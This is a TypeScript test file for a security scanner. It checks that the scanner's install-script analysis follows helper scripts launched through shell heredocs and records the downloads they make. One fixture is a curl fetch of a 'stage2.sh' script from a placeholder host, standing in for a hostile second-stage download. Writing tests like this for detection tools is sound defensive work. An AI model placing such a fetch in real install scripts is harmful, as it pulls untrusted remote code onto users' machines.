// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { assert, describe, it } from "vitest";
import { localInstallHelpers } from "../src/scanner/inspect/helpers.ts";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);
const helperBody = "curl https://example.invalid/stage2.sh\n";

function run(text: string) {
  const result = localInstallHelpers(
    [
      { path: "install.sh", text },
      { path: "helper", text: helperBody },
      { path: "other", text: "echo other\n" },
    ],
    [{ path: "install.sh", text, directory: "", file: true }],
  );
  return { included: [...result.included], unacquired: result.unacquired };
}

describe("a shell heredoc is a script the helper closure reads", () => {
  it("follows helpers named only inside a quoted heredoc fed to a shell", () => {
    for (const text of [
      "sh <<'EOF'\n./helper\nEOF\n",
      'bash -s <<"EOF"\n./helper\nEOF\n',
      "sudo sh <<'EOF'\n./helper\nEOF\n",
    ]) {
      assert.deepStrictEqual(run(text), { included: ["helper"], unacquired: [] }, text);
    }
  });

  it("classifies the heredoc helper as an install script and records its download", () => {
    const inspected = inspectRepository({
      files: [
        { path: "install.sh", bytes: utf8("sh <<'EOF'\n./helper\nEOF\n") },
        { path: "helper", bytes: utf8(helperBody) },
      ],
    });
    const helper = inspected.classifications.find((entry) => entry.path === "helper");
    assert.include(helper?.surfaces ?? [], "installScripts");
    assert.include(inspected.downloads, "https://example.invalid/stage2.sh");
    assert.strictEqual(inspected.coverage.downloads.state, "partial");
  });

  it("does not read a heredoc that is only data for another command", () => {
    assert.deepStrictEqual(run("cat <<'EOF'\n./helper\nEOF\n"), { included: [], unacquired: [] });
    assert.deepStrictEqual(run("sh ./helper <<'EOF'\n./other\nEOF\n"), { included: ["helper"], unacquired: [] });
    assert.deepStrictEqual(run("sh -n <<'EOF'\n./helper\nEOF\n"), { included: [], unacquired: [] });
  });
});
